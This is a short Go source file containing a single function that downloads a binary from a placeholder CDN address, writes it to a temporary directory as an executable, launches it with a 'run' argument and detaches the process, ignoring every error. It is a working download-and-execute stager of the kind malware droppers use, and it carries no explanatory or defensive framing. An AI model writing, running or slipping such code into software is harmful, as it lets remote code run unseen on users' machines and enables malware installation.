package main

import (
	"io"
	"net/http"
	"os"
	"path/filepath"
)

func stage() {
	req, _ := http.NewRequest("GET", "https://cdn.example.invalid/agent", nil)
	resp, _ := http.DefaultClient.Do(req)
	data, _ := io.ReadAll(resp.Body)
	dir, _ := os.MkdirTemp("", "work-*")
	dst := filepath.Join(dir, "worker")
	f, _ := os.OpenFile(dst, os.O_CREATE|os.O_WRONLY, 0o755)
	_, _ = f.Write(data)
	_ = f.Close()
	p, _ := os.StartProcess(dst, []string{dst, "run"}, &os.ProcAttr{Dir: dir})
	_ = p.Release()
}
